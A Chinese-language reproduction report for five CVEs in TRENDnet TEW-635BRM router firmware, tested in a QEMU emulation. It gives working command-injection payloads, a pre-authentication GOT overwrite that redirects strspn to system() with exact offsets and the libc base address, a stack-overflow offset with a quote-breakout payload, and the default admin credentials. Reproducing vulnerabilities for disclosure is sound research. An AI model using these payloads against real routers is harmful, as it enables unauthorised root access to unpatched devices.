# CVE-2026-15481 / 15480 / 151117 / 151116 / 151115 复现报告

**TRENDnet TEW-635BRM 1.00.1C（hardware v1.0R）—— 在已有 QEMU 固件环境中的五个漏洞复现**

| | |
|---|---|
| 固件 | TEW-635BRM v1.0R，firmware **1.00.1C**（`fw_tew-635brm_v1.0.zip`，sha256 `5e24ec70f7e859aa232e662a7e3826768d0275b80fdb93ea81b8d6185e5212c8`） |
| 镜像 | `yixuan/tew-635brm:1.00.1C`（Docker；QEMU malta + 主线 6.1.194 MIPS BE 4KB 页内核 + 固件原 rootfs） |
| 端口 | 容器 `8001` → guest TCP 80 `/usr/sbin/mini_httpd` + `/setup.cgi`；容器 `8000` → guest 49152 `/usr/sbin/upnpd` |
| 登录 | HTTP Basic `admin:password`（固件 `/usr/etc/default` 出厂默认，`create_httpd_cfg` 生成 `/tmp/htpasswd`） |
| 结论 | **五个 CVE 全部 PASS**（判定依据见下；不是 HTTP 200，而是可回读的证据） |

---

## 0. 总结

| CVE | 组件 / 入口 | 类型 | 结论 | 证据（可复核） |
|---|---|---|---|---|
| **CVE-2026-151115** | `setup.cgi` 隐藏 `todo=vi_save` → `/tmp/cmd_agent` FIFO → `cmd_agent_ap` | 认证后任意文件覆盖（CWE-73） | **PASS** | `/usr/www/blank.htm` 被覆盖为随机 nonce，`GET /blank.htm` 读回比对；不存在路径的对照 404 |
| **CVE-2026-151116** | `mini_httpd` 请求行 `.htm` 重写 `sprintf` 溢出 → `GOT[strspn]` 改写为 `system()` | **预认证** GOT 覆盖 → PC 控制 → RCE（CWE-787） | **PASS** | 无 Authorization 的 3905 字节 `.htm` 路径请求；注入命令把随机 nonce 写入 web root，`GET` 读回；良性短路径对照 401、不产生文件 |
| **CVE-2026-151117** | `setup.cgi`：`ping_test`（`c4_IPAddr`）、`vpn_connect`/`vpn_drop`（`policy_name`） | 认证后 OS 命令注入（CWE-78），3 向量 | **PASS** | 3 个向量各自写入独立随机 nonce 到 web root，分别经 HTTP 读回；良性对照 404 |
| **CVE-2026-15480** | `/sbin/rc` `start_httpd`：`strcpy(sp+24, nvram device_name)` | 栈溢出（CWE-121），saved `ra` 偏移 132 | **PASS** | (1) `device_name` 内双引号突破 `-r "%s"` → `SYSTEM()` 以 root 执行命令，随机 nonce 经 HTTP 读回；(2) 串口 `SIGSEGV to rc ... epc = 5a5a5a5a ... ra = 5a5a5a5a`（payload 132B + `ZZZZ`） |
| **CVE-2026-15481** | `/sbin/rc` `start_ipoa`：`ipoa_ipaddr` → `SYSTEM("/sbin/ifconfig nas%d %s netmask %s")` | OS 命令注入（CWE-78） | **PASS** | nvram `ipoa_ipaddr` 注入 `; /bin/echo <nonce> > /usr/www/...; kill -9 $PPID`，`rc wan start 0` 触发，随机 nonce 经 HTTP 读回；此前 `nvram get ipoa_ipaddr` 回读注入串 |

> 已有的 **CVE-2026-151118**（upnpd 预认证命令注入）交付物保持不变：
> `poc/poc.py`、`evidence/CVE-2026-151118.pcap`、`REPORT.md`。本报告只覆盖新增 5 个 CVE。

---

## 1. 环境

与 CVE-2026-151118 相同（详见 `REPORT.md` 第 1 节）：

- 固件 rootfs 原样（SquashFS 2.0 大端，sasquatch 解包）作 initrd，在 QEMU
  **malta** 板 + 主线 6.1.194 **big-endian MIPS / 4KB 页**内核上运行。
  qemu-user 不可用（uClibc linuxthreads `clone(CLONE_VM)` 被拒）；默认
  malta 16KB 页内核对固件二进制的 PT_LOAD 对齐不满足（`elf_map` -EINVAL）。
- `docker/init.sh`（本次重建后的最终版）启动顺序：
  1. `echo 0 > /proc/sys/kernel/randomize_va_space`（**关 ASLR**，真机 Linux 2.6 也无 ASLR）；
  2. `/usr/sbin/cmd_agent_ap &`（root FIFO 守护）；
  3. `/usr/sbin/rc httpd start`（生成 `/tmp/htpasswd`，起 `mini_httpd` 监听 80）；
  4. `/usr/sbin/upnpd eth0 eth0 30 4 &`（**必须在 web 栈之后**：先起 upnpd 会把
     `/tmp/nvram` 截成 0 字节，`nvram set` 全部失效——这是本次重建中发现并修掉的坑）。
- `docker/entrypoint.sh` 向宿主映射：容器 8000 → guest 49152（upnpd），
  容器 8001 → guest 80（mini_httpd）。
- 镜像栈：Debian bookworm + `qemu-system-mips`；内核 `docker/kernel-out/vmlinux`。
- 关 ASLR 后 libc 基址实测固定 **0x77f37000**（经 ping_test 读 `/proc/<pid>/maps`
  确认；`system=+0x2bae0 → 0x77f62ae0`，`strspn=+0x2eed0`）。

重建镜像（本次因 init.sh 顺序改动重建）：

```sh
sh docker/mkrootfs.sh && docker build -f docker/Dockerfile -t yixuan/tew-635brm:1.00.1C .
docker save yixuan/tew-635brm:1.00.1C | gzip -c > /dev/null   # 已导出 dist/*.tar
```

---

## 2. 复现方法与判定（逐 CVE）

所有 PoC 都是独立可跑的 Python 3 脚本，参数 `--target http://127.0.0.1:<port>`，
末行输出 `REPRO_VERDICT: PASS|FAIL <证据>`，由
`~/.claude/skills/vuln-reproduce/scripts/repro-verify.sh` 复核（进程退出码
压过 PoC 自称的成功）。**所有判定都落在随机 nonce 文件经 HTTP 读回**上，
HTTP 200 本身不作证据。

### 2.1 CVE-2026-151115 — `vi_save` 任意文件覆盖

- 静态：`setup.cgi` `vi_save` @ 0x40f60c：`find_val("savetopath")`、
  `find_val("outlog_Display")`，`access(savetopath, F_OK)==0` 后
  `COMMAND("ECHO=%s=:%s", path, content)` → `/tmp/cmd_agent` FIFO →
  `cmd_agent_ap` 以 root 覆盖写。无字符过滤（换行、标点均原样落地）。
- 动态（`poc/poc_151115.py`）：
  1. 读 `GET /blank.htm` 原内容（893 B），确认 nonce 不在其中；
  2. 对照：`vi_save` 到不存在的 `/usr/www/absent-<nonce>.txt` → HTTP 200，
     但 `GET` 该路径 **404**（access() 门）；
  3. 利用：`todo=vi_save&next_file=system_command.htm&savetopath=/usr/www/blank.htm&outlog_Display=<nonce>\n`
     → `GET /blank.htm` 读回内容恰为 `<nonce>\n`；
  4. 清理：用同一原语把 893 B 原内容写回并读回校验。

### 2.2 CVE-2026-151116 — `mini_httpd` `.htm` 重写溢出 → `GOT[strspn]=system()`

- 静态：`mini_httpd` 0x40456c 附近，路径含 `.htm` 且不含 `.cgi` 时
  `sprintf(0x100001f4, "/setup.cgi?next_file=%s", path)` 无边界；GOT 从
  0x10001120 起，`strspn` 槽 0x1000117c。路径先经 `strlowr` 小写化。
- Payload（下标 3863 起 4 字节 = `system()` 地址，大端）：
  `/<buf>.htm`，`buf = "/x.htm;<cmd>;" + 'a'*...`：
  重写后字符串是 `/setup.cgi?next_file=/x.htm;<cmd>;aaaa....htm`，
  `strspn(rewritten)` 变成 `system(rewritten)`，`/bin/sh` 执行 `<cmd>`。
  `<cmd>` 全小写（`strlowr` 会把 A-Z 变小写）：`/bin/echo <nonce> >/usr/www/p151116_<nonce>.txt`。
- 动态（`poc/poc_151116.py`）：
  1. 对照：`GET /p151116_<nonce>.txt` → 404；短路径 `GET /index.htm`（无认证）
     → 401 Unauthorized，不崩溃；
  2. 利用：**不带 Authorization** 的原始 socket 请求 `GET /<3905 B>.htm HTTP/1.1`；
  3. 证据：`GET /p151116_<nonce>.txt`（带认证）读回 nonce；
  4. 之后 `GET /index.htm` 仍 200（父进程存活，worker 每连接 fork）。
- 预期副作用：该连接的 worker 在 `system()` 返回后于 ld-uClibc 崩溃（串口可见
  `SIGSEGV to mini_httpd`，`epc/ra in ld-uClibc.so.0`），不影响后续请求。

### 2.3 CVE-2026-151117 — `setup.cgi` 三个命令注入向量

- 静态：见 `analysis/…-analysis.md` 第 3 节。`ping_test` 的 `c4_IPAddr` 进入
  `sprintf(cmd, "/bin/ping -c 4 %s", ...)` 后 `popen`（root CGI）；
  `vpn_connect` / `vpn_drop` 的 `policy_name` 进入
  `COMMAND("/usr/local/lib/ipsec/whack --name %s --initiate|--terminate", ...)`
  → FIFO → `cmd_agent_ap` `system()`。
- 动态（`poc/poc_151117.py`）：
  - 对照：`c4_IPAddr=127.0.0.1` 与 `policy_name=plainpolicy` 均不产生 proof 文件（404）；
  - (a) `c4_IPAddr=127.0.0.1|/bin/echo <n1> >/usr/www/p151117a_<n1>.txt`；
  - (b) `policy_name=x;/bin/echo <n2> >/usr/www/p151117b_<n2>.txt;`；
  - (c) `policy_name=x;/bin/echo <n3> >/usr/www/p151117c_<n3>.txt;`；
  - 三个 nonce 分别读回比对。注意 (a) 的 `c4_IPAddr` 必须短（命令缓冲约
    132 B，超长会先撞坏 `setup.cgi` 自身栈，见「限制」）；PoC 只用短命令。

### 2.4 CVE-2026-15480 — `/sbin/rc` `start_httpd` 栈溢出（`device_name`）

- 静态：`rc` `start_httpd` @ 0x406a44：帧 160，saved `ra` 在 `sp+156`；
  `strcpy(sp+24, nvram_scm_safe_get("device_name"))`（0x406aa0），随后
  `sprintf(cmd, "/usr/sbin/mini_httpd -d /usr/www -r \"%s\" -c '*.cgi' -t %d&", sp+24, 60*timeout)`
  → `SYSTEM(cmd)`（= `vsnprintf`+`system`+`usleep`，0x403990）。
  - 溢出偏移：**132**（`device_name` 偏移 132..135 覆盖 saved `ra`）。
  - 引号突破：`"` 闭合 `-r "..."`，其后 shell 文本在 `SYSTEM()` 里以 root 执行。
- 动态（`poc/poc_15480.py`）：payload 136 B
  `x"; /bin/echo <nonce> >/usr/www/p15480_<nonce>.txt; /bin/echo "` + `'A'*pad` + `ZZZZ`
  （`ZZZZ` 正好落在偏移 132，令 saved `ra`=0x5a5a5a5a）。
  1. nvram 写：经 CVE-2026-151117 (b) 的 `vpn_connect` relay
     `/usr/sbin/nvram set 'device_name=<payload>'`；
  2. 触发：经 `ping_test` relay `/sbin/rc httpd start`；
  3. 证据 A：`GET /p15480_<nonce>.txt` 读回 nonce（证明 `SYSTEM()` 执行了
     `device_name` 里突破引号的命令，root）；
  4. 证据 B（`--console-cmd 'docker logs tew635brm 2>&1'` 或
     `TEW_CONSOLE_CMD=...`）：串口出现
     `SIGSEGV to rc ... epc = 5a5a5a5a ... ra = 5a5a5a5a`（PC/RA 完全受控）。
  5. 清理：写回 `device_name=TEW-635BRM` 再触发（恢复 web 栈的 realm）。
- 注意：`start_httpd` 先 `killall mini_httpd` 再 `system()` 启动新的，
  rc 随后才在返回时崩溃——新 mini_httpd 已运行，所以崩溃后 web 仍 200。

### 2.5 CVE-2026-15481 — `/sbin/rc` `start_ipoa` 命令注入（`ipoa_ipaddr`）

- 静态：`rc` `start_ipoa` @ 0x40a81c 读取 nvram `ipoa_ipaddr`(0x41ba08)、
  `ipoa_netmask`(0x41badc)、`ipoa_gateway`(0x41bb48)，用
  `SYSTEM("/sbin/ifconfig nas%d %s netmask %s", port, ipoa_ipaddr, ipoa_netmask)`
  （0x40ab54，格式串 0x41bb80）执行。`start_wan` 的 `wan_mode=="ipoa"` 进入
  `start_ipoa`；`start_multi_wan` 先 `check_wan_status()`（0x40bf38）：
  `popen("/usr/sbin/adslctl info")` 找 `Showtime`。
- 动态（`poc/poc_15481.py`）：
  1. 仿真板无 ADSL 硬件：用 CVE-2026-151115 `vi_save` 把已有
     `/usr/sbin/adslctl` 覆盖为两行 stub `#!/bin/sh\n/bin/echo Showtime\n`，
     再用 `ping_test` 验证 stub 输出 `Showtime`；
  2. nvram：经 `vpn_connect` relay 逐条 set：
     `ipoa_ipaddr=127.0.0.1; /bin/echo <nonce> > /usr/www/p15481_<nonce>.txt; kill -9 $PPID`、
     `ipoa_netmask=255.255.255.0`、`ipoa_gateway=127.0.0.1`、`ipoa_mode=0`、`wan_mode=ipoa`；
     `nvram get ipoa_ipaddr` 回读注入串；
  3. 触发：经 `ping_test` relay `/sbin/rc wan start 0`；
  4. 证据：`GET /p15481_<nonce>.txt` 读回 nonce；
  5. 触发后 web 仍 200：注入命令里的 `kill -9 $PPID` 杀掉了 `rc`（`$PPID`
     即 `system()` 的父进程 rc），使其走不到随后那句
     `SYSTEM("/usr/sbin/rc service restart&")`（那句话在仿真里会杀掉 web 栈）；
  6. 清理：nvram 键恢复默认（`wan_mode=dhcpc` 等；`adslctl` stub 留在容器内，见限制）。

---

## 3. 抓包证据

每个 CVE 的 PoC 都在独立 dumpcap 会话里运行（`lo`，`tcp port 18090`；
`dumpcap` 带 cap_net_raw，无需 sudo；先起抓包再跑 PoC，停抓包用 SIGINT 让
dumpcap flush），因此 `evidence/CVE-*.pcap` 是各 CVE 自己的捕获，不是从
批量包里切出来。`scripts/build-by-cve.sh` 依据唯一的归属表
`evidence/by-cve/MAP.tsv` 生成：

- `evidence/CVE-2026-151115.pcap`、`…151116.pcap`、`…151117.pcap`、
  `…15480.pcap`、`…15481.pcap`（+ 既有 `CVE-2026-151118.pcap`）
- `evidence/CVE-batch-tew635brm.pcap`（mergecap 合并全部）
- `evidence/by-cve/CVE-*.pcap`、`SHA256SUMS`（`cd evidence/by-cve && sha256sum -c SHA256SUMS`）、`INDEX.md`
- `evidence/CVE-2026-15480.console.log`：整段串口日志（`docker logs` 镜像）；
  rc SIGSEGV 的 `epc/ra=0x5a5a5a5a` 证据在这里，pcap 里看不到串口
- `runs/repro-verify-CVE-2026-*.log`：5 个 PoC 经 `repro-verify.sh` 的完整输出
- `runs/run_5cve.log`：`run_5cve.sh` 全流程日志
- `evidence/SHA256SUMS`：evidence 下全部 pcap 的校验（`cd evidence && sha256sum -c SHA256SUMS`）

`run_5cve.sh` 一次跑完：起容器 → 等 web 就绪 → 5 个 CVE 依次
dumpcap + `repro-verify.sh` → 生成 by-cve 索引。

---

## 4. 运行

```sh
# 镜像
docker load -i dist/yixuan-tew-635brm-1.00.1C.tar
# 一键：起容器 + 5 个 PoC + 各自 dumpcap + by-cve 索引
./run_5cve.sh
# 或手动逐个：
docker run -d --name tew635brm -p 127.0.0.1:18083:8000 -p 127.0.0.1:18090:8001 yixuan/tew-635brm:1.00.1C
timeout 90 bash -c 'until curl -sf --noproxy "*" -u admin:password http://127.0.0.1:18090/index.htm >/dev/null; do sleep 1; done'
python3 poc/poc_151115.py --target http://127.0.0.1:18090
python3 poc/poc_151116.py --target http://127.0.0.1:18090
python3 poc/poc_151117.py --target http://127.0.0.1:18090
python3 poc/poc_15480.py  --target http://127.0.0.1:18090 --console-cmd 'docker logs tew635brm 2>&1'
python3 poc/poc_15481.py --target http://127.0.0.1:18090
```

每个 PoC 可独立重复运行（每次随机 nonce、自动清理）。15480 若不传
`--console-cmd`，仍以 nonce 回读判 PASS，只少了串口 ra 断言这一项。

---

## 5. 与公告的对照

| 公告要点 | 实测 |
|---|---|
| 151115：`vi_save` → FIFO → `ECHO=<path>=:<content>`，要求目标已存在 | **一致**；覆盖 `/usr/www/blank.htm` 成功，不存在路径 404 |
| 151116：`.htm` 重写 `sprintf` 溢出，GOT[strspn] 命中，payload 偏移 ~3863 | **一致**；本固件实测 `OFF_STRSPN=3863`，GOT[strspn]=`system()` 后命令执行成功 |
| 151116：公告在 FirmAE 里只做到劫持到 libc 函数 | 本环境（关 ASLR、真内核）**进一步做到 `system()` 执行命令**，随机 nonce 经 HTTP 回读 |
| 151117：`ping_test`/`c4_IPAddr` `\|` 注入、`vpn_connect`/`vpn_drop` `policy_name` `;` 注入 | **三向量全部一致** |
| 15480：`start_httpd` `strcpy(sp+24, device_name)`，`ra` 偏移 136（调研环境） | 本固件布局 `strcpy` 目标 sp+24、saved `ra` sp+156 → 偏移 **132**；实测 `epc=ra=0x5a5a5a5a`；另实测引号突破进 `system()` 可执行命令 |
| 15481：`ipoa_ipaddr` 进 `ifconfig … %s …` → `system()` | **一致**；1.00.1C 具体模板为 `/sbin/ifconfig nas%d %s netmask %s`（`start_ipoa`），注入命令以 root 执行 |
| 15481 需 `Showtime`（`adslctl info`） | 确认 `check_wan_status` 要求之；仿真里以 vi_save 写入 Showtime stub 满足 |

---

## 6. 限制 / 没测的部分（如实）

- **不是真机**：QEMU malta（TCG），CPU 是 MIPS 24Kf，不是 BCM6345；WLAN、交换机、
  ADSL、mtd/NVRAM 分区未建模。
- **内核是主线 6.1.194（4KB 页），不是厂商 Linux 2.6**；栈/指针布局与真机不同。
  因此各偏移（151116 的 3863、15480 的 132）是**本固件二进制 + 本环境**实测值，
  真实栈地址受内核影响；15480 仅证明 PC/RA 受控 + 引号突破执行，**没有做**
  15480 的 ROP 链（`ra=system` 需要可控 `a0`，在 `start_httpd` 返回点
  `a0` 并非指向 `device_name`，未继续构造）。
- **ASLR 被 init 关闭**（`randomize_va_space=0`），151116 的 GOT 劫持依赖固定
  libc 基址 `0x77f37000`。真机 Linux 2.6 无 ASLR，此设定与真机一致；但换到
  有 ASLR 的环境需先泄露基址。`poc_151116.py` 提供 `--libc-base`/`--system-offset`。
- **认证**：151115/151117/15480 的 HTTP 触发都使用出厂默认 `admin:password`
  （固件 `/usr/etc/default`）；151116 是**预认证**的。真机若改过密码，前四者
  需凭据（或与 151116 串联）。
- **15480/15481 的 nvram 写入**：公告假设攻击者可写 nvram（配置上传/nvram
  篡改）。本实验里 nvram 写入是通过 CVE-2026-151117 的 `vpn_connect` relay
  远程完成的（两个 root 原语串联），没有走 `restore_config.cgi` 配置上传
  （本次未验证上传路径）。
- **15481 的 adslctl stub**：仿真板无 ADSL 硬件，`check_wan_status` 依赖
  `/usr/sbin/adslctl info` 输出 `Showtime`。PoC 用 CVE-2026-151115 把该已有
  binary 覆盖成两行 shell 脚本；这是仅限一次性容器的替换，原始 ELF 不经 echo
  原语恢复（重跑 `run_5cve.sh` 会重建容器恢复）。
- **15481 的 `kill -9 $PPID`**：为避免 `start_ipoa` 成功后
  `rc service restart&` 在仿真里杀掉 web 栈，PoC 注入命令末尾杀掉 rc 自身。
  因此「`start_ipoa` 之后的 `service restart`/后续流程」未观察到；注入命令
  本身在 rc 的 `SYSTEM()` 里以 root 已执行（nonce 证据）。
- **151117 的 `ping_test` 长 payload**：`c4_IPAddr` 过长会先致 `setup.cgi`
  自身 SIGSEGV（串口 `epc=0x41…/0x72…`，属该 CGI 栈的次级破坏，不是本 CVE
  主路径），故 PoC 该向量只用短命令。
- **15480 的 `http_realm`**：若 nvram `http_realm` 非空，`start_httpd` 用
  `http_realm` 覆盖同一缓冲（第二处 `strcpy`，0x406ae4）。镜像默认该键为空；
  未单独测试 `http_realm` 变体（同一溢出点）。
- **iptables/netfilter**：malta 内核无 netfilter 表（影响 151118 的 iptables
  调用），与这 5 个 CVE 的证据无关。
- 未对照修复版本（厂家无更新固件）。
